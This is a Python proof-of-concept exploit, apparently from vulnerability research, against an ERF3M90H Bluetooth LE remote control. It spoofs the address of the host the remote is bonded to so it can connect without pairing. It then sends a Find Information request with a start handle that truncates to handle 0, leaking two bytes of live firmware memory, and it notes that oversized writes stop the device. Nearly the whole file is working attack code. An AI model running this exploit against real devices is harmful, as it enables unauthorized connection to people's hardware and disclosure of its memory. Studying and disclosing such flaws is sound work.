#!/usr/bin/env python3
"""Proof of concept for ERF3M90H-F6: an ERF3M90H remote answers a Find
Information request for handle 0, which is outside its attribute table, and
returns two bytes of live memory.

Connects to the remote presenting the address of the host it is already bonded
to, asks about handle 0 twice, and writes to another attribute in between to
show that the two bytes track memory rather than a constant.

  1. Connect on the bonded host's address. No pairing is performed.
  2. Send Find Information, opcode 0x04, with start handle 0x0100. The remote
     reads the range as single bytes, so the start arrives as 0x00.
  3. Write a short value to handle 0x1F.
  4. Send the same request again and compare the two bytes.

Handle 0 indexes the entry below the table, where the 24-byte table header sits
at 0x01AAF8: attNum 83, uuidLen 0, and null pointers. The response builder at
0x000110A8 uses that header as an attribute and returns two bytes that are not
the UUID of an attribute. The value differs between connections: 0x2901, 0x0201
and 0x0254 are examples. It is 0x0000 after a write to handle 0x1F.

The peer does not select the address. Six copies of the address 0x00000008 in a
writable attribute do not make the remote read from that address, so this reads
one site, not memory of the attacker's choosing.

Requires an nRF52840 dongle running pc-ble-driver connectivity firmware.
Addresses are supplied on the command line; none are compiled in.
"""


from __future__ import annotations

import argparse
import sys
import time
from queue import Empty, Queue

from pc_ble_driver_py import config

config.__conn_ic_id__ = "NRF52"

from pc_ble_driver_py.ble_driver import (  # noqa: E402
    BLEConfig,
    BLEConfigConnGatt,
    BLEDriver,
    BLEDriverObserver,
    BLEGapAddr,
    BLEGapConnParams,
    BLEGapIOCaps,
    BLEGapScanParams,
    BLEGapSecKDist,
    BLEGapSecParams,
    BLEGapSecStatus,
    BLEGattcWriteParams,
    BLEGattExecWriteFlag,
    BLEGattWriteOperation,
)

CFG_TAG = 1
TARGET = None  # set from --target

H_NAME = 0x0003  # Device Name, read to prove the remote still answers
H_ATVV_CMD = 0x001F
H_ATVV_AUDIO = 0x0021
H_ATVV_CTL = 0x0024
H_HID_OUT_5E = 0x004C
H_HID_OUT_5F = 0x004F
H_VENDOR_7E61 = 0x0053

ATT_MTU = 247

# The remote requests exactly these and retries three times. They are granted
# in on_gap_evt_conn_param_update_request, not used for the CONNECT_IND: the
# firmware only tests them on the update path, and dictating latency 79 at link
# setup gets the connection dropped with 0x3E before the first event.
CONNECT_MIN_INTERVAL_MS = 15
CONNECT_MAX_INTERVAL_MS = 30
CONNECT_LATENCY = 0
CONNECT_TIMEOUT_MS = 6000
CONNECT_SETTLE_S = 0.2

# The link looks up until the 6 s supervision timeout expires, so any wait that
# is meant to tell a running remote from a stopped one must exceed it.
SUPERVISION_TIMEOUT_S = 6.0

VERBOSE = 0

GAP_ROLES = {0x01: "central", 0x02: "peripheral"}
HVX_TYPES = {0x01: "notification", 0x02: "indication"}

HANDLES = {
    H_NAME: "Device Name",
    H_ATVV_CMD: "ATVV.cmd",
    H_ATVV_AUDIO: "ATVV.audio",
    H_ATVV_CTL: "ATVV.ctl",
    H_HID_OUT_5E: "HID output report 0x5E",
    H_HID_OUT_5F: "HID output report 0x5F",
    H_VENDOR_7E61: "vendor 0x7E61",
}


def hname(handle: int) -> str:
    name = HANDLES.get(handle)
    return f"0x{handle:04x}" + (f" {name}" if name else "")


def hexdump(data: bytes, width: int = 16) -> str:
    rows = []
    for off in range(0, len(data), width):
        chunk = data[off:off + width]
        text = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
        rows.append(f"           {off:04x}  {chunk.hex(' '):<{width * 3}} {text}")
    return "\n".join(rows)


class Remote(BLEDriverObserver):
    """A central that presents the bonded host's address and speaks ATT."""

    def __init__(self, port: str, baud: int = 1000000,
                 att_mtu: int = ATT_MTU) -> None:
        self.port = port
        self.att_mtu = att_mtu
        self.driver = BLEDriver(serial_port=port, baud_rate=baud)
        self.driver.observer_register(self)
        self.conn_handle: int | None = None
        self.peer: BLEGapAddr | None = None
        self.events: Queue = Queue()
        self.mtu = 23
        self.notifications: list[tuple[int, bytes]] = []
        self.t0 = 0.0

    # -- lifecycle ---------------------------------------------------------

    def open(self) -> None:
        self.vsay(1, f"opening {self.port}")
        self.driver.open()
        cfg = BLEConfigConnGatt()
        cfg.att_mtu = self.att_mtu
        cfg.conn_cfg_tag = CFG_TAG
        self.driver.ble_cfg_set(BLEConfig.conn_gatt, cfg)
        self.driver.ble_enable()
        self.vsay(1, f"stack enabled, conn_gatt att_mtu={self.att_mtu} tag={CFG_TAG}")

    def close(self) -> None:
        if self.conn_handle is not None:
            self.vsay(1, f"disconnecting handle {self.conn_handle}")
            try:
                self.driver.ble_gap_disconnect(self.conn_handle)
                time.sleep(0.3)
            except Exception as exc:
                self.vsay(1, f"disconnect failed: {exc}")
        try:
            self.driver.close()
        except Exception as exc:
            self.vsay(1, f"driver close failed: {exc}")

    def elapsed(self) -> float:
        return time.time() - self.t0 if self.t0 else 0.0

    def say(self, msg: str) -> None:
        print(f"{self.elapsed():7.3f}s  {msg}", flush=True)

    def vsay(self, level: int, msg: str) -> None:
        if VERBOSE >= level:
            print(f"{self.elapsed():7.3f}s  | {msg}", flush=True)

    def put(self, event: str, value=None) -> None:
        self.vsay(2, f"queue += {event} {value!r}")
        self.events.put((event, value))

    # -- driver events -----------------------------------------------------

    def on_gap_evt_adv_report(self, ble_driver, conn_handle, peer_addr, rssi,
                              adv_type, adv_data):
        addr = _addr(peer_addr)
        mine = addr == TARGET
        if VERBOSE >= 2 or (VERBOSE >= 1 and mine):
            records = getattr(adv_data, "records", {}) or {}
            fields = " ".join(
                f"{k}={bytes(v).hex()}" for k, v in records.items()
            ) if VERBOSE >= 2 else ""
            self.vsay(1, f"adv {addr} type={adv_type} rssi=-{rssi}"
                         f"{' <- TARGET' if mine else ''} {fields}".rstrip())
        if self.peer is None and mine:
            self.peer = peer_addr
            self.vsay(1, f"latched peer {addr} (type={peer_addr.addr_type})")

    def on_gap_evt_connected(self, ble_driver, conn_handle, peer_addr, role,
                             conn_params):
        self.conn_handle = conn_handle
        self.vsay(1, f"CONNECT_IND handle={conn_handle} peer={_addr(peer_addr)} "
                     f"role={GAP_ROLES.get(role, role)} "
                     f"interval={conn_params.max_conn_interval_ms}ms "
                     f"latency={conn_params.slave_latency} "
                     f"timeout={conn_params.conn_sup_timeout_ms}ms")
        self.put("connected", conn_handle)

    def on_gap_evt_disconnected(self, ble_driver, conn_handle, reason):
        self.conn_handle = None
        self.say(f"disconnected by peer: {reason}")
        text = str(reason)
        if "remote_user_terminated" in text:
            if self.elapsed() >= 4.0:
                self.vsay(1, "0x13 at about 5 s: the remote terminates when "
                             "encryption has not completed")
            else:
                self.vsay(1, f"0x13 at {self.elapsed():.3f}s: too early for that "
                             "timer, so the firmware terminated on purpose")
        elif "failed_to_be_established" in text:
            self.vsay(1, "0x3E: the link never came up. The remote never answered "
                         "our CONNECT_IND, so nothing in the GATT flow ran")
        elif "conn_interval_unacceptable" in text:
            self.vsay(1, "0x3B: the remote rejected the connection interval")
        self.put("disconnected", reason)

    def on_gap_evt_sec_params_request(self, ble_driver, conn_handle, peer_params):
        if VERBOSE >= 1 and peer_params is not None:
            self.vsay(1, f"peer sec params bond={peer_params.bond} "
                         f"mitm={peer_params.mitm} lesc={peer_params.lesc} "
                         f"io_caps={peer_params.io_caps} "
                         f"keys={peer_params.min_key_size}-{peer_params.max_key_size}")
        self.put("sec_params_request")

    def on_gap_evt_auth_status(self, ble_driver, conn_handle, error_src, bonded,
                               sm1_levels, sm2_levels, kdist_own, kdist_peer,
                               auth_status=None):
        self.vsay(1, f"auth_status err_src={error_src} sm1={sm1_levels} "
                     f"sm2={sm2_levels} kdist_own={kdist_own} kdist_peer={kdist_peer}")
        self.put("auth_status", (bonded, auth_status))

    def on_gap_evt_conn_sec_update(self, ble_driver, conn_handle, conn_sec):
        self.vsay(1, "link encrypted; the termination timer is cancelled")
        self.put("conn_sec", conn_sec)

    def on_gap_evt_conn_param_update_request(self, ble_driver, conn_handle,
                                             conn_params):
        # Grant verbatim: the firmware tests interval == 9 and latency == 0x4f
        # before accepting them.
        self.say(
            f"conn param request {conn_params.min_conn_interval_ms}-"
            f"{conn_params.max_conn_interval_ms}ms latency="
            f"{conn_params.slave_latency} timeout={conn_params.conn_sup_timeout_ms}ms"
            " -> granting"
        )
        try:
            self.driver.ble_gap_conn_param_update(conn_handle, conn_params)
        except Exception as exc:
            self.say(f"conn param update failed: {exc}")

    def on_gap_evt_conn_param_update(self, ble_driver, conn_handle, conn_params):
        self.say(
            f"conn params now {conn_params.max_conn_interval_ms}ms "
            f"latency={conn_params.slave_latency}"
        )

    def on_gattc_evt_exchange_mtu_rsp(self, ble_driver, conn_handle, status, att_mtu):
        self.mtu = att_mtu
        self.say(f"ATT MTU = {att_mtu}, longest single write {att_mtu - 3} bytes")
        self.put("mtu", att_mtu)

    def on_gatts_evt_exchange_mtu_request(self, ble_driver, conn_handle, client_mtu):
        self.say(f"peer requests MTU {client_mtu}")
        for reply in dict.fromkeys([min(client_mtu, self.att_mtu), 23]):
            try:
                self.driver.ble_gatts_exchange_mtu_reply(conn_handle, reply)
                break
            except Exception:
                continue
        else:
            self.say("could not answer the MTU request")
            return
        self.mtu = max(self.mtu, min(client_mtu, self.att_mtu))
        self.say(f"ATT MTU = {self.mtu} (peer-initiated)")
        self.put("mtu", self.mtu)

    def on_gap_evt_data_length_update_request(self, ble_driver, conn_handle,
                                              data_length_params):
        self.vsay(1, "data length update request -> accepting defaults")
        try:
            self.driver.ble_gap_data_length_update(conn_handle, None, None)
        except Exception as exc:
            self.vsay(1, f"data length update failed: {exc}")

    def on_gattc_evt_write_rsp(self, ble_driver, conn_handle, status, error_handle,
                               attr_handle, write_op, offset, data):
        self.vsay(1, f"write_rsp {hname(attr_handle)} status={status} "
                     f"op={write_op} err_handle=0x{error_handle:04x}")
        self.put("write_rsp", (attr_handle, str(status)))

    def on_gattc_evt_read_rsp(self, ble_driver, conn_handle, status, error_handle,
                              attr_handle, offset, data):
        self.put("read_rsp", (attr_handle, str(status), bytes(data or b"")))

    def on_gattc_evt_hvx(self, ble_driver, conn_handle, status, error_handle,
                         attr_handle, hvx_type, data):
        payload = bytes(data)
        self.notifications.append((attr_handle, payload))
        self.say(f"notify {hname(attr_handle)} {payload.hex()} "
                 f"({len(payload)} bytes, {HVX_TYPES.get(hvx_type, hvx_type)})")
        if VERBOSE >= 2:
            print(hexdump(payload), flush=True)

    # -- operations --------------------------------------------------------

    def wait(self, kind: str, timeout: float):
        self.vsay(2, f"wait for {kind} up to {timeout}s")
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                event, value = self.events.get(timeout=0.2)
            except Empty:
                continue
            if event == kind:
                return value
            if event == "disconnected":
                return None
            self.vsay(2, f"wait({kind}) discarded {event}")
        self.vsay(1, f"wait({kind}) timed out after {timeout}s")
        return None

    def _issue(self, params, handle: int, timeout: float, label: str) -> str | None:
        if self.conn_handle is None:
            return "link down"
        self.vsay(1, f"{label} on {hname(handle)}")
        try:
            self.driver.ble_gattc_write(self.conn_handle, params)
        except Exception as exc:
            self.vsay(1, f"ble_gattc_write raised {type(exc).__name__}: {exc}")
            return f"{type(exc).__name__}: {exc}"
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                event, value = self.events.get(timeout=0.2)
            except Empty:
                continue
            if event == "write_rsp":
                return None if "success" in value[1].lower() else value[1]
            if event == "disconnected":
                return "disconnected"
            self.vsay(2, f"{label} discarded {event}")
        return "timeout"

    def write(self, handle: int, data: bytes, timeout: float = 2.0) -> str | None:
        """ATT_WRITE_REQ. The remote answers, so the status is meaningful."""
        params = BLEGattcWriteParams(
            write_op=BLEGattWriteOperation.write_req,
            flags=BLEGattExecWriteFlag.prepared_cancel,
            handle=handle, data=bytearray(data), offset=0,
        )
        return self._issue(params, handle, timeout,
                           f"write_req {data.hex()} ({len(data)} bytes)")

    def write_cmd(self, handle: int, data: bytes) -> str | None:
        """ATT_WRITE_CMD. No response is defined, so there is nothing to wait on."""
        if self.conn_handle is None:
            return "link down"
        params = BLEGattcWriteParams(
            write_op=BLEGattWriteOperation.write_cmd,
            flags=BLEGattExecWriteFlag.prepared_cancel,
            handle=handle, data=bytearray(data), offset=0,
        )
        self.vsay(1, f"write_cmd {hname(handle)} <- {data.hex()} "
                     f"({len(data)} bytes)")
        try:
            self.driver.ble_gattc_write(self.conn_handle, params)
        except Exception as exc:
            return f"{type(exc).__name__}: {exc}"
        return None

    def prepare(self, handle: int, data: bytes, offset: int,
                timeout: float = 2.0) -> str | None:
        """One ATT_PREPARE_WRITE_REQ. The remote queues it until execute."""
        params = BLEGattcWriteParams(
            write_op=BLEGattWriteOperation.prepare_write_req,
            flags=BLEGattExecWriteFlag.prepared_write,
            handle=handle, data=bytearray(data), offset=offset,
        )
        return self._issue(params, handle, timeout,
                           f"prepare at offset {offset}, {len(data)} bytes")

    def execute(self, handle: int, timeout: float = 3.0) -> str | None:
        """ATT_EXECUTE_WRITE_REQ. The remote joins the queue and applies it."""
        params = BLEGattcWriteParams(
            write_op=BLEGattWriteOperation.execute_write_req,
            flags=BLEGattExecWriteFlag.prepared_write,
            handle=handle, data=bytearray(b""), offset=0,
        )
        return self._issue(params, handle, timeout, "execute")

    def read(self, handle: int, timeout: float = 3.0,
             offset: int = 0) -> tuple[bytes | None, str | None]:
        if self.conn_handle is None:
            return None, "link down"
        try:
            self.driver.ble_gattc_read(self.conn_handle, handle, offset)
        except Exception as exc:
            return None, type(exc).__name__
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                event, value = self.events.get(timeout=0.2)
            except Empty:
                continue
            if event == "read_rsp" and value[0] == handle:
                if "success" not in value[1].lower():
                    return None, value[1].split(".")[-1]
                return value[2], None
            if event == "disconnected":
                return None, "disconnected"
        return None, "timeout"

    def exchange_mtu(self, mtu: int) -> None:
        if not mtu or self.conn_handle is None:
            return
        try:
            self.driver.ble_gattc_exchange_mtu_req(self.conn_handle, mtu)
            self.wait("mtu", 3)
        except Exception as exc:
            self.say(f"MTU request failed: {type(exc).__name__}: {exc}")

    def liveness(self, label: str = "liveness") -> bool:
        """Read Device Name. A running remote answers; a stopped one cannot.

        The link stays up until the 6 s supervision timeout expires, so a read
        is the only prompt way to tell a live peer from a stopped one.
        """
        print("")
        print(f"--- {label} ---")
        if self.conn_handle is None:
            print("  link already down: the remote stopped or terminated")
            return False
        data, err = self.read(H_NAME)
        if data is None:
            print(f"  read 0x0003 failed ({err}): the remote is not answering")
            return False
        print(f"  read 0x0003 = {data.hex()} "
              f"({data.decode('ascii', 'replace')}): the remote is alive")
        return True

    def settle(self, seconds: float) -> None:
        """Wait past the supervision timeout and report how the link ended."""
        deadline = time.time() + seconds
        while time.time() < deadline and self.conn_handle is not None:
            time.sleep(0.1)
        if self.conn_handle is None:
            print(f"  link down within {seconds:.0f}s")
        else:
            print(f"  link still present after {seconds:.0f}s")

    def connect(self, timeout: float, spoof: str | None) -> bool:
        if spoof:
            octets = [int(x, 16) for x in spoof.split(":")]
            self.driver.ble_gap_addr_set(BLEGapAddr(BLEGapAddr.Types.public, octets))
            self.vsay(1, f"own address set to {spoof} (public)")
        self.vsay(1, f"scanning for {TARGET}, interval 100ms window 100ms, "
                     f"up to {timeout:.0f}s")
        self.driver.ble_gap_scan_start(
            scan_params=BLEGapScanParams(interval_ms=100, window_ms=100,
                                         timeout_s=int(timeout))
        )
        deadline = time.time() + timeout
        while time.time() < deadline and self.peer is None:
            time.sleep(0.05)
        try:
            self.driver.ble_gap_scan_stop()
        except Exception:
            pass
        if self.peer is None:
            return False
        time.sleep(CONNECT_SETTLE_S)
        self.vsay(1, f"connecting: interval {CONNECT_MIN_INTERVAL_MS}-"
                     f"{CONNECT_MAX_INTERVAL_MS}ms latency {CONNECT_LATENCY} "
                     f"timeout {CONNECT_TIMEOUT_MS}ms tag={CFG_TAG}")
        self.driver.ble_gap_connect(
            address=self.peer,
            scan_params=BLEGapScanParams(interval_ms=100, window_ms=100, timeout_s=10),
            conn_params=BLEGapConnParams(
                min_conn_interval_ms=CONNECT_MIN_INTERVAL_MS,
                max_conn_interval_ms=CONNECT_MAX_INTERVAL_MS,
                conn_sup_timeout_ms=CONNECT_TIMEOUT_MS,
                slave_latency=CONNECT_LATENCY,
            ),
            tag=CFG_TAG,
        )
        if self.wait("connected", 15) is None:
            return False
        self.t0 = time.time()
        self.say("connected; 5.0 s to encrypt")
        return True

    def encrypt(self, timeout: float = 6.0) -> bool:
        dist = BLEGapSecKDist(enc=True, id=True, sign=False, link=False)
        params = BLEGapSecParams(
            bond=True, mitm=False, lesc=False, keypress=False,
            io_caps=BLEGapIOCaps.none, oob=False,
            min_key_size=7, max_key_size=16,
            kdist_own=dist, kdist_peer=dist,
        )
        self.vsay(1, "SMP pairing_req: bond=1 mitm=0 lesc=0 io_caps=none "
                     "(Just Works), keys 7-16")
        self.driver.ble_gap_authenticate(self.conn_handle, params)
        deadline = time.time() + timeout
        replied = False
        while time.time() < deadline:
            try:
                event, value = self.events.get(timeout=0.2)
            except Empty:
                continue
            if event == "sec_params_request" and not replied:
                replied = True
                self.vsay(1, "sec_params_reply(success, sec_params=None) as central")
                # As central, sec_params must be None here.
                self.driver.ble_gap_sec_params_reply(
                    self.conn_handle, BLEGapSecStatus.success,
                    sec_params=None, keyset=None,
                )
            elif event == "conn_sec":
                self.say(f"encrypted: {value}")
            elif event == "auth_status":
                bonded, status = value
                self.say(f"auth_status bonded={bonded} status={status}")
                return bool(bonded)
            elif event == "disconnected":
                return False
            else:
                self.vsay(2, f"encrypt() discarded {event}")
        self.vsay(1, f"no auth_status within {timeout}s")
        return False


def _addr(gap_addr: BLEGapAddr) -> str:
    return ":".join(f"{b:02X}" for b in gap_addr.addr)


def base_args(description: str) -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(
        description=description,
        formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--port", default="<SERIAL_PORT>",
                    help="serial port of the nRF52840 dongle")
    ap.add_argument("--target", required=True,
                    help="the remote's Bluetooth address")
    ap.add_argument("--as", dest="spoof", required=True,
                    help="the address of the host the remote is bonded to, "
                         "which the remote publishes in its advertising payload")
    ap.add_argument("--scan-timeout", type=float, default=60)
    ap.add_argument("-v", "--verbose", action="count", default=0)
    return ap


# The remote reads the Find Information handle range as single bytes, so a
# start handle of 0x0100 arrives as 0x00. Handle 0 is one entry below the
# attribute table, where the 24-byte table header sits at 0x01AAF8: attNum 83,
# uuidLen 0, and null pointers. The response builder at 0x000110A8 uses that
# header as an attribute and returns two bytes for it.
TRUNCATED_START = 0x0100
TABLE_HEADER = 0x01AAF8
RESPONSE_BUILDER = 0x000110A8


class Discoverer(Remote):
    def on_gattc_evt_desc_disc_rsp(self, ble_driver, conn_handle, status,
                                   descriptors):
        self.put("desc", (str(status), list(descriptors or [])))

    def find_information(self, start: int, end: int,
                         timeout: float = 3.0) -> tuple[str, list]:
        """One ATT_FIND_INFORMATION_REQ, opcode 0x04."""
        if self.conn_handle is None:
            return "link down", []
        self.vsay(1, f"find_information 0x{start:04x}-0x{end:04x}")
        try:
            self.driver.ble_gattc_desc_disc(self.conn_handle, start, end)
        except Exception as exc:
            return f"{type(exc).__name__}: {exc}", []
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                event, value = self.events.get(timeout=0.2)
            except Empty:
                continue
            if event == "desc":
                return value
            if event == "disconnected":
                return "disconnected", []
        return "timeout", []

    def probe_handle_zero(self, label: str) -> list[int]:
        print("")
        print(f"--- {label}: Find Information with start handle "
              f"0x{TRUNCATED_START:04x} ---")
        status, items = self.find_information(TRUNCATED_START, TRUNCATED_START)
        print(f"  status {status}, {len(items)} entries")
        uuids = []
        for item in items:
            handle = getattr(item, "handle", None)
            uuid = getattr(item, "uuid", None)
            value = getattr(uuid, "value", None) if uuid is not None else None
            if value is None:
                print(f"    {item}")
                continue
            # pc-ble-driver-py returns a 16-bit value it has a name for as an
            # enum member, 0x0000 included. Take the number out of it.
            number = int(getattr(value, "value", value))
            uuids.append(number)
            where = f"0x{handle:04x}" if handle is not None else "?"
            print(f"    handle {where}  two bytes 0x{number:04x}")
        return uuids


def banner(text: str) -> None:
    print("")
    print(f"=== {text} ===")


def main() -> int:
    global TARGET, VERBOSE
    ap = base_args(__doc__)
    ap.add_argument("--stir", default="0x1f:41414141",
                    help="HANDLE:HEX written between the two probes, to show "
                         "that the two bytes track live memory. Keep the value "
                         "at 24 bytes or fewer: a longer value stops the "
                         "remote. Empty skips the write")
    ap.add_argument("--settle", type=float, default=3.0)
    args = ap.parse_args()

    TARGET = args.target.upper()
    VERBOSE = args.verbose

    stir = None
    if args.stir:
        handle_text, _, hex_text = args.stir.partition(":")
        stir = (int(handle_text, 0), bytes.fromhex(hex_text))
        if len(stir[1]) > 24:
            print("--stir carries more than 24 bytes, which stops the remote. "
                  "Shorten it.")
            return 1

    remote = Discoverer(args.port)
    remote.open()
    first: list[int] = []
    second: list[int] = []
    try:
        if not remote.connect(args.scan_timeout, args.spoof):
            print("the remote never advertised")
            return 1

        banner("step 1: ask about handle 0, which is outside the table")
        first = remote.probe_handle_zero("first probe")

        if stir and remote.conn_handle is not None:
            banner(f"step 2: write {stir[1].hex()} to {hname(stir[0])}")
            err = remote.write(stir[0], stir[1])
            print(f"  write_req: {err or 'accepted'}")

        banner("step 3: ask about handle 0 again")
        second = remote.probe_handle_zero("second probe")

        remote.liveness("after both probes")
        remote.settle(args.settle)
    finally:
        remote.close()

    banner("result")
    if not first and not second:
        print("  The remote answered neither probe with an entry. The leak was "
              "not reproduced on this run.")
        return 3
    show = ", ".join(f"0x{u:04x}" for u in first) or "none"
    print(f"  first probe       {show}")
    show = ", ".join(f"0x{u:04x}" for u in second) or "none"
    print(f"  second probe      {show}")
    print("")
    print(f"  Handle 0 selects the table header at 0x{TABLE_HEADER:06X}, which "
          f"is not an attribute. The response builder at "
          f"0x{RESPONSE_BUILDER:06X} returns two bytes for it.")
    if first != second:
        print("  The value changed between the probes, so it tracks live "
              "memory rather than a constant.")
    else:
        print("  The value was the same on both probes in this run. It "
              "differs between connections.")
    print("  The peer does not select the address, so this reads one site, "
          "not memory of the attacker's choosing.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
